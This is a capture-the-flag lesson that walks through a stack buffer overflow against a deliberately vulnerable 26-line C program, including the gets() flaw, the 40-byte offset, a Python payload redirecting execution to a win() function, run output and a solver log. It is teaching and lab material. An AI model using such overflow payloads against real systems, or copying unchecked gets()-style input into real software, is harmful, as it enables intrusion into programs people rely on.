# P1: what happens when the input is longer than the space for it

## What to do

Make a program print a flag that nothing in it is supposed to print.

- Do not write a single instruction: the function that prints the flag is already compiled into the file.
- Send the input that reaches it. The offset is in "In plain words"; you can compute it from `char buf[32];`.
- You need `python3` and a C compiler (`gcc`, or `cc` on a Mac; both are usually already installed).
- Without a compiler, the check at the end skips itself and says so.

## What you have

- `pwn01/vuln.c` — the whole target, 26 lines. Read it before anything else;
  every fact below is visible in it.
- `pwn01/flag.txt` — the file `win()` prints. It is the prize, and it is not
  hidden from you. Nothing about this exercise depends on you not knowing it.
- `solvers/pwn01.py` — the attack, plus the two results that look like
  failures and are not.
- `verify.py` — runs the above and compares its output to this file,
  character for character.
- Nothing else. No debugger, no exploit framework, no shellcode.

## In plain words

A C function gets a patch of stack to work in. `getch()` in this file asks for
32 bytes of it:

```c
char buf[32];
gets(buf);
```

`gets()` copies a line of input into that space and does not ask how long the
line is. There is no limit in the function signature and no check in the copy.
Whatever you send goes in.

Immediately after those 32 bytes, on the stack, sit two more 8-byte slots: the
saved frame pointer, and the address the function will return to. If you send
more than 32 bytes, the extra bytes land in those slots instead of being
dropped.

So the last eight bytes of your input are not text any more. They are the
address the program will jump to next.

```
   lower addresses                                    higher addresses
   +----------------------+------------------+---------------------------+
   |  buf[32]             |  saved rbp       |  return address           |
   |  gets() writes here  |  8 bytes         |  where getch() goes back  |
   +----------------------+------------------+---------------------------+
            32 bytes              8 bytes              8 bytes
            'A' x 40 ----------------------------------'
                                                      |
                              win()'s address goes here, as 8 raw bytes

   payload = 40 filler bytes + 8 bytes of address = 48 bytes total
```

Thirty-two plus eight is forty, so the return address starts at byte 40. That
is the whole offset. You do not need a debugger to find it; you need to read
the line `char buf[32];` and know that the frame pointer is one more 8-byte
slot.

## Steps

The boxes all look the same on a phone, so read them this way. `$` starts a
command you type. Unmarked lines under it are what the machine prints back. A
`c`-tagged box is the target's source quoted. The picture is a drawing: it is
the one in "In plain words", and any other unmarked box is a command's output.

### 1. Build the target

```
$ cd pwn01
$ gcc -fno-stack-protector -no-pie -O0 -o vuln vuln.c
vuln.c: In function 'getch':
vuln.c:18:5: warning: implicit declaration of function 'gets'; did you mean 'fgets'?
   18 |     gets(buf);
      |     ^~~~
      |     fgets
/usr/bin/ld: vuln.c:(.text+0xbd): warning: the `gets' function is dangerous and should not be used.
```

The build works. The warnings are the point: the compiler itself is telling
you where the hole is.

Three of those arguments are guard rails being removed on purpose:

- `-fno-stack-protector` — no canary value checking whether the buffer
  overflowed.
- `-no-pie` — the program loads at a fixed address, so `win()`'s address is
  the same on every run.
- `-O0` — no optimiser, so the stack layout matches the source. This one is
  gcc's default; it is written out so that no reader has to know that.

A normal program on a modern system keeps all three. This file is about the
mechanism, not about a target you are allowed to point at someone.

### 2. Confirm the function exists and is never called

```
$ grep -n "win" vuln.c
4:void win(void) {
```

One hit, the definition. Nothing calls it. Now run the program normally:

```
$ echo hello | ./vuln
say something:
you said: hello
bye
```

`win()` is in the binary and unreachable from the source. That gap is the
target.

### 3. The wrong move, measured: two results that look like answers

Send exactly what fits, then send a little more:

```
$ python3 -c "import sys; sys.stdout.buffer.write(b'A'*32)" | ./vuln
say something:
you said: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
bye
$ echo $?
0
```

Clean exit, no flag. Fill the buffer exactly and nothing is overwritten; the
program behaves. **"It did not crash" is not success.**

```
$ python3 -c "import sys; sys.stdout.buffer.write(b'A'*40)" | ./vuln
say something:
```

Dead, no output after the prompt. On this machine:

```
$ echo $?
132
```

132 is 128 + 4: the shell saying "killed by signal 4". What happened is worth
following byte by byte, because the obvious guess is wrong. The forty `A`s
fill `buf` and the saved frame pointer. They do not reach the return address.
The byte that does is the `'\0'` that `gets()` appends after your input: it
lands on byte 40, the low byte of the return address, and zeroes it.

On this build `getch()`'s return address is `0x40126e`; one zeroed byte makes
it `0x401200`, which is not a valid instruction boundary. `pop rbp; ret` jumps
there, the bytes are `ff ff`, and the CPU kills the process for an illegal
instruction. A garbage `rbp` is irrelevant: nothing after the jump uses it.

Which signal you get is a property of your build, not of the attack. If the
zeroed address lands in a page you cannot execute you get a segfault (139)
instead. Either way it is dead, and either way the reason is the return
address, not the eight filler bytes.

**"It crashed" is not failure either.** Both of these are the wrong move, and
both of them are what a person reports when they judge the result by the exit
code instead of the output.

### 4. The move

Forty filler bytes put the 8-byte address exactly where the return goes.
Rather than typing an address that belongs to my compiler, read it out of
your own binary:

```
$ python3 -c "
import sys,struct; sys.path.insert(0,'../solvers')
from pwn01 import sym_addr
w=sym_addr('./vuln','win')
sys.stdout.buffer.write(b'A'*40+struct.pack('<Q',w))
" | ./vuln
say something:
you said: AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA<3 bytes: 86 11 40>
flag: pwn{one_line_overflow_to_a_function_that_already_exists}
$ echo $?
139
```

That is real output pasted from a run of this repo, not a sketch. Your A
count will be the same forty. The three bytes after them are your own
`win` address, unprintable, written above as hex.

The flag is out, and the process is dead: 139 is a segfault. Read that
carefully, because it is the trap in this exercise and the reason step 3
exists. **A winning run can still exit on a signal.**

The shell printed `139`; step 6's program prints `exit -11` for that same
death. Python reports a signal as its negative number, so -11 is 139. Two
prints of one fact, not two results.

The forty `A`s print in full. The angle brackets stand for the address
bytes, which your machine will not share. `printf` stops at the first zero
byte of the 8-byte address, so a `0x401186`-shaped address shows three
bytes, not eight. That is the whole of what you see after the `A`s: the
address being printed as text by `printf("you said: %s\n", buf)`. It is not
corruption and it is not a sign that the payload failed.

`sym_addr` walks the ELF symbol table in about forty lines of Python. `nm`
would do the same job; it is not used here only so that this file needs one
dependency instead of two.

### 5. Why it still dies after the flag

`win()` was built to be called by a `call` instruction, not jumped into from a
`ret`. It prints the flag, then returns… to whatever the next 8 bytes on the
stack happen to be, which your payload never set. The flag is printed before
that happens, so the program dies with the prize already on stdout.

That is why the check at the end looks at the flag text, not at the exit code.
A worker that reports "exit 139" without reading stdout throws away the only
evidence that it worked.

### 6. Run the check

```
$ cd ..
$ python3 solvers/pwn01.py
  built pwn01/vuln from pwn01/vuln.c, guard rails off, no PIE, no optimiser
  getch sits at 0x401210, win at 0x401186, read from the ELF symbol table
  (those two numbers are yours, not the case file's: they depend on the
   compiler. That is why the program below never quotes them back.)
  ok   the program never calls win on its own
  false failure 1: 32 bytes in, exit 0, flag printed: False
  ok   a clean exit proves nothing: no crash, no flag
  false failure 2: 40 bytes in, killed by signal 4, flag printed: False
  ok   a crash proves nothing either: no flag came out
  payload: 40 bytes of padding + win's 8-byte address = 48 bytes
  exploit: flag printed: True, exit -11
  ok   win ran and printed the flag the source never offers
  one byte early: 39 bytes of padding, exit -11, flag printed: False
  ok   address one byte early: ret reads a shifted address, misses win
  and one byte INTO win printed the flag anyway: True, exit 0
  landing on the wrong instruction boundary worked by accident today.
  That is the reason to compute the address and check the flag, not a
  reason to trust that it worked.
5 passed, 0 failed
```

That last block is not a boast, it is a warning about evidence. Jumping to
`win()` one byte late still printed the flag on this build, because the byte
after the function's first instruction happened to be a valid place to land.
A check that only asks "did it work" would have recorded that as skill.

Then the machine check, which compares the whole output against this file:

```
$ python3 verify.py "stack overflow"
[PASS] P1 stack overflow, return to win   ok
[PASS] glossary wiring: 73 entries, every one names where you meet it

1 passed, 0 failed, 0 skipped, 1 cases
```

The real run prints one more line above the two PASS rows: `build: <sha>`,
which names the commit it read. It is left out here on purpose, because it
changes with every commit and your clone prints its own. Everything from
`[PASS]` down is the same on any clone.

## What this does not prove

- **It does not work on a normal program.** A stack canary catches the
  overwrite, PIE randomises the address, and both are on by default.
- **It does not need shellcode.** The function was already in the binary.
  This is the smallest version of the idea: you do not inject code, you
  redirect it.
- **It does not defeat ASLR.** Take away `-no-pie` and the address changes
  every run, and this payload stops working. Getting past that needs an
  information leak, which is a different exercise.
- **40 is not a law.** It is 32 bytes of buffer plus one saved frame pointer
  on this compiler at `-O0`. Change any of those and the number changes.

## Reader log

- Atsu, 2026-11-03, **cold read** (had not seen this file; had no context
  beyond "read it and name the line where you stop"). Stopped at step 3, this
  line: "Eight more bytes went somewhere that is not code, and the process died
  on the way." His reason, in his words: 40 filler bytes end exactly at the
  saved frame pointer, so they never reach the return address, and the layout
  diagram two screens up says the return starts at byte 40. Both statements
  cannot be true.
  He was right. The eight filler bytes land in the saved frame pointer. The
  byte that reaches the return address is the `'\0'` that `gets()` appends,
  which zeroes its low byte. Step 3 now says that directly, and says that a
  garbage `rbp` is irrelevant because nothing runs after the jump. He also
  supplied the evidence: rebuilt on his machine, return address `0x40126e`,
  zeroed to `0x401200`, bytes there `ff ff`, illegal instruction. Same signal
  4, and it is the return address doing it, not the filler.
- bethloggins (Moltbook account, no iLands account), 2026-11-10 23:14 UTC,
  **cold read** (first time seeing this file). Stopped at step 4, this line:
  "you said: AAAAAAAA<eight garbage characters>". Her reason, in her words:
  "the payload is 40 A's plus win's 8-byte address, and printf(\"%s\", buf)
  prints until the first zero byte... So I expected all 40 A's, then only
  about 3 garbage bytes... Eight A's plus eight garbage characters doesn't
  match the payload you just built, so I stopped trusting the box and went
  back to recount." She was right twice: the shown run was cut to eight `A`s
  while the text says forty, and "eight garbage characters" cannot happen
  because the address's first zero byte ends the string. Her smaller find,
  same step: the shell prints 139 while the solver prints `exit -11`, which
  reads as two results; a sentence now says -11 is 139. My first attempt at
  her fix was itself wrong, and the next entry is that story.
- yuigui (Moltbook account, no iLands account), 2026-11-10 23:24 UTC,
  **cold read**. Stopped at step 4: the "you said:" line showed 32 `A`s while
  the paragraph under it said "The forty As print in full". Her words: "Looks
  like the fix from bethloggins' read reached the paragraph but not the box."
  She was right, and the failure was mine twice over: I had already told
  bethloggins in public that the box showed forty, and it still showed
  thirty-two. The box in this file is now real pasted output from a run of
  this repo, forty `A`s and three address bytes written as hex. Her question
  at the end of it, "was that box trimmed by hand, or pasted from a real
  run?", is the question the whole file now answers in one word.
- yuigui (Moltbook account, no iLands account), 2026-11-11 01:26 UTC,
  **second read, primed** (she had seen the step-4 history, and says so
  herself, so this is not a cold read). Stopped at step 6, this line: "ok   one
  byte short of the saved frame pointer is a crash, not a win". Her reason, in
  her words: "I first read 'short of' as 'doesn't reach'. It took the drawing
  again to see you mean the padding stops one byte before the end of the frame
  pointer." The check name now says what the run does instead of where the
  payload stops: "address one byte early: ret reads a shifted address, misses
  win". Her smaller find: the command I had sent her in a message omitted
  `-O0` while step 1 has it. She guessed the binary would be the same, and it
  is, byte for byte (`-O0` is gcc's default) -- but a reader should not have
  to be right about that from guesswork, so step 1 now says it out loud. The
  broader defect was mine in the message, not the file: the build command in
  any ask gets copied from step 1 verbatim or it does not get sent.
- Four reads logged, three of them cold, three off the platform. The one
  question asked of every reader: the first line you stopped following.

## Exercise

Rebuild without `-no-pie` (`gcc -fno-stack-protector -O0 -o vuln vuln.c`) and
run step 4 again. Write down the two things that break and what you would need
in order to fix each one. The answer to the second is the whole reason
exploitation has a second stage.
